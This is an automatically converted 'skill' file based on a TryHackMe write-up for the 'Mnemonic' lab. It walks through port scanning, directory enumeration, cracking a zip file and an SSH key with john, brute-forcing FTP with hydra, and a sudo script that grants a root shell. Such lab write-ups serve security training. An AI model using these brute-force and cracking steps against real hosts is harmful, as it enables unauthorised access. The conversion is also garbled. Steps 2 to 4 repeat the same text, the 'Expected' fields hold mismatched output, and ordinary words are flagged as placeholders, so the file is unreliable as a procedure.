---
id: challenge-mnemonic-577271
name: Mnemonic
description: Scan with nmap nmap -sC -sV -p- -vv -oN nmap.txt IP Output:
category: crypto
triggers: [mnemonic, rsa, unknown]
tools: [nmap, gobuster, wget, file, john, hydra]
artifacts: [.txt]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: xnomas-tryhackme-writeups-3dd1e338044d
source_type: challenge
version: 1.0.0
level: technique
depends_on: [crypto-category-overview]
references: [skill:crypto-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Mnemonic

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `xnomas-tryhackme-writeups-3dd1e338044d.json` (`TECH-52DE3B912F7E5DC7`)
**Source validation:** `imported`

## When to use

- Mnemonic
- rsa
- Unknown

## Steps

### 1. How many ports are open?

Scan with nmap nmap -sC -sV -p- -vv -oN nmap.txt IP Output:

**Expected:** Not shown: 65532 closed ports Reason: 65532 resets PORT STATE SERVICE REASON VERSION 21/tcp open ftp syn-ack ttl 63 vsftpd 3.0.3 80/tcp open http syn-ack ttl 63 Apache httpd 2.4.29 ((Ubuntu)) | http-methods: |_ Supported Methods: POST OPTIONS HEAD GET | http-robots.txt: 1 disallowed entry |_/webmasters/* |_http-server-header: Apache/2.4.29 (Ubuntu) |_http-title: Site doesn't have a title (text/html). 1337/tcp open ssh syn-ack ttl 63 OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0) | 

### 2. What is the name of the secret file?

On Kali all wordlists can be found in the /usr/share/wordlists/ directory* We can enumerate the website, with gobuster gobuster dir -u http://IP -w common.txt -t 15 output: gobuster dir -u http://IP/webmasters -w common.txt -t 15 output: I ran two instances of gobuster: gobuster dir -u http://IP/webmasters/backups/ -w directory-list-2.3-medium.txt -t 15 -x zip,7z,gzip and gobuster dir -u http://IP/webmasters/backups/ -w directory-list-2.3-medium.txt -t 15 -x js,php,py,txt,html,db And let it go f

```bash
/.hta (Status: 403)
/.htpasswd (Status: 403)
/.htaccess (Status: 403)
/index.html (Status: 200)
/robots.txt (Status: 200)
/server-status (Status: 403)
/webmasters (Status: 301)
```

**Expected:** output: gobuster dir -u http://IP/webmasters -w common.

### 3. What is the name of the secret file? (command 2)

On Kali all wordlists can be found in the /usr/share/wordlists/ directory* We can enumerate the website, with gobuster gobuster dir -u http://IP -w common.txt -t 15 output: gobuster dir -u http://IP/webmasters -w common.txt -t 15 output: I ran two instances of gobuster: gobuster dir -u http://IP/webmasters/backups/ -w directory-list-2.3-medium.txt -t 15 -x zip,7z,gzip and gobuster dir -u http://IP/webmasters/backups/ -w directory-list-2.3-medium.txt -t 15 -x js,php,py,txt,html,db And let it go f

```bash
/.hta (Status: 403)
/.htpasswd (Status: 403)
/.htaccess (Status: 403)
/admin (Status: 301)
/backups (Status: 301)
/index.html (Status: 200)
```

**Expected:** output: gobuster dir -u http://IP/webmasters -w common.

### 4. What is the name of the secret file? (command 3)

On Kali all wordlists can be found in the /usr/share/wordlists/ directory* We can enumerate the website, with gobuster gobuster dir -u http://IP -w common.txt -t 15 output: gobuster dir -u http://IP/webmasters -w common.txt -t 15 output: I ran two instances of gobuster: gobuster dir -u http://IP/webmasters/backups/ -w directory-list-2.3-medium.txt -t 15 -x zip,7z,gzip and gobuster dir -u http://IP/webmasters/backups/ -w directory-list-2.3-medium.txt -t 15 -x js,php,py,txt,html,db And let it go f

```bash
john --wordlists=rockyou.txt ziphash

Using default input encoding: UTF-8
Loaded 1 password hash (PKZIP [32/64])
Will run 3 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
00385007         (backups.zip/backups/note.txt)
1g 0:00:00:02 DONE (2021-01-09 05:05) 0.4291g/s 6122Kp/s 6122Kc/s 6122KC/s 00661690..00257gbjr
Use the "--show" option to display all of the cracked passwords reliably
Session completed
```

**Expected:** output: gobuster dir -u http://IP/webmasters -w common.

### 5. Credentials

Inside the note.txt file we have a message: Documented artifact: @vill James new ftp username: ***** we have to work hard

### 6. ftp password?

Time for some hydra Use the following syntax hydra -l USER_FROM_NOTE -P rockyou.txt IP ftp -V -f -t 15 obviously, you will have to replace the options that are specific to you. Sometimes it reducing the number of threads to maybe 4 works better. See for yourself. Now that we have the password, lets login! wget -r ftp://[user]:[password]@IP/ now lets look for all the files, we can use find to achieve this. cd IP; find . -type f

```bash
./data-4/id_rsa
./data-4/not.txt
./.bash_logout
./.profile
./.bashrc
```

**Expected:** ftp> ls drwxr-xr-x 2 0 0 4096 Jul 13 21:16 data-1 drwxr-xr-x 2 0 0 4096 Jul 13 21:17 data-10 drwxr-xr-x 2 0 0 4096 Jul 13 21:16 data-2 drwxr-xr-x 2 0 0 4096 Jul 13 21:16 data-3 drwxr-xr-x 4 0 0 4096 Jul 14 18:05 data-4 drwxr-xr-x 2 0 0 4096 Jul 13 21:16 data-5 drwxr-xr-x 2 0 0 4096 Jul 13 21:17 data-6 drwxr-xr-x 2 0 0 4096 Jul 13 21:17 data-7 drwxr-xr-x 2 0 0 4096 Jul 13 21:17 data-8 drwxr-xr-x 2 0 0 4096 Jul 13 21:17 data-9

### 7. ssh password?

Why do we even need one? We have the ssh key! Just slap some chmod 600 on it and we can connect right? Wrong.

```bash
john --wordlist=rockyou.txt sshhash

john --show sshhash
```

**Expected:** Enter passphrase for key '{target_ip}/data-4/id_rsa':

### 8. root.txt

we are condor, how can we escalate to root? check sudo -l. We can run examplecode.py as sudo, interesting, lets do it! So it's a lie, can we see the source code?? cat /bin/examplecode.py and we see something interesting. When we quit with 0, there is more than one option. Using . we get command execution with root permissions. Think how to get a shell and the flag is yours! (maybe hash it first :) ) Documented artifact: ------------information systems script beta-------- --------------------------------------------------- --------------------------------------------------- --------------------------------------------------- --------------------------------------------------- --------------------------------------------------- --------------------------------------------------- ----------------@author villwocki------------------ Running... #Network Connections [1] #Show İfconfig [2] #Show ip route [3] #Show Os-release [4] #Root Shell Spawn [5] #Print date [6] #Exit [0] Select:5 Running 

**Expected:** we see the source code?? cat /bin/examplecode.

## Placeholders to review

`PKZIP`, `DONE`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
